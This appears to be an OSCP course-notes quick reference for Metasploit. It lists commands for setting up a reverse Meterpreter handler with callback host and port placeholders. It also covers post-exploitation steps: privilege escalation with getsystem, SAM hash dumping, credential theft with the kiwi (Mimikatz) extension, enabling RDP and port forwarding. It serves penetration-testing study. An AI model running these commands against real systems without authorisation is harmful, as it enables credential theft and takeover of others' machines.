---
title: Metasploit
description: Quick reference for Metasploit workspaces, handlers, Meterpreter sessions,
  and payload use.
tags:
  - oscp
  - reference
  - metasploit
  - course-notes
---

# Metasploit

## Related notes

[[README#Practice exam workflow|Practice methodology]] · [[OSCP/Reference/00-Reference-Index|Reference index]]

Commands preserved from the original reference. Replace angle-bracket placeholders before running; check your installed tool’s help for version-specific options. See [[README#Exam rules|exam restrictions]] before using Metasploit or Meterpreter.

## Command reference

```text
sudo msfdb run                                            # start Metasploit with database support
msf6 > workspace -a <WORKSPACE>                           # create or switch to a workspace
msf6 > db_nmap <OPTIONS>                                  # run nmap and import results into the database
msf6 > use exploit/multi/handler                          # configure a generic payload listener
msf6 > set payload windows/x64/meterpreter/reverse_tcp    # choose a Windows x64 Meterpreter reverse payload
msf6 > set LHOST <LHOST>                                  # set callback IP
msf6 > set LPORT <LPORT>                                  # set callback port
msf6 > run                                                # start the handler or selected module

# Meterpreter
meterpreter > getuid                                            # show current user context
meterpreter > getsystem                                         # attempt local privilege escalation to SYSTEM
meterpreter > hashdump                                          # dump local SAM hashes
meterpreter > load kiwi                                         # load Mimikatz extension
meterpreter > creds_all                                         # dump credentials with kiwi
meterpreter > lsa_dump_sam                                      # dump SAM secrets with kiwi
meterpreter > run post/multi/recon/local_exploit_suggester      # suggest local privesc modules
meterpreter > run post/windows/manage/enable_rdp                # enable RDP on target
meterpreter > portfwd add -l <LPORT> -p <RPORT> -r 127.0.0.1    # forward a remote port through session
meterpreter > sessions -u <ID>                                  # upgrade shell session to Meterpreter
```

Payload generation lives in [[OSCP/Reference/Shells#Msfvenom|Msfvenom]].
